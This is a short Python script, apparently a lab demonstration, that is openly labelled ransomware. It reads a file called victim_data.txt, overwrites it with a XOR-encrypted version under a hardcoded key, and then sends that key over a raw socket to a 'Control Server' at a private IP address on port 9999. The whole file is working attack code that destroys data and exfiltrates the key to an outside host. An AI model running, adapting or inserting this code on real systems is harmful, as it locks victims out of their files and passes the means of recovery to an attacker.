import socket

def xor_cipher(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def run_ransomware():
    target_file = "victim_data.txt"
    key = b"HackerSecretKey123"

    # 1. Read the target file
    try:
        with open(target_file, "rb") as f:
            plaintext = f.read()
    except FileNotFoundError:
        print("[-] Error: Create victim_data.txt first!")
        return

    # 2. Encrypt contents inplace using XOR
    ciphertext = xor_cipher(plaintext, key)
    with open(target_file, "wb") as f:
        f.write(ciphertext)
    print("[+] Target file has been successfully encrypted.")

    # 3. Exfiltrate the key to our Ubuntu Control Server
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("192.168.56.104", 9999))
        s.send(key)
        s.close()
        print("[+] Symmetric verification key exfiltrated safely.")
    except Exception as e:
        print(f"[-] Key delivery failed: {e}")

if __name__ == "__main__":
    run_ransomware()
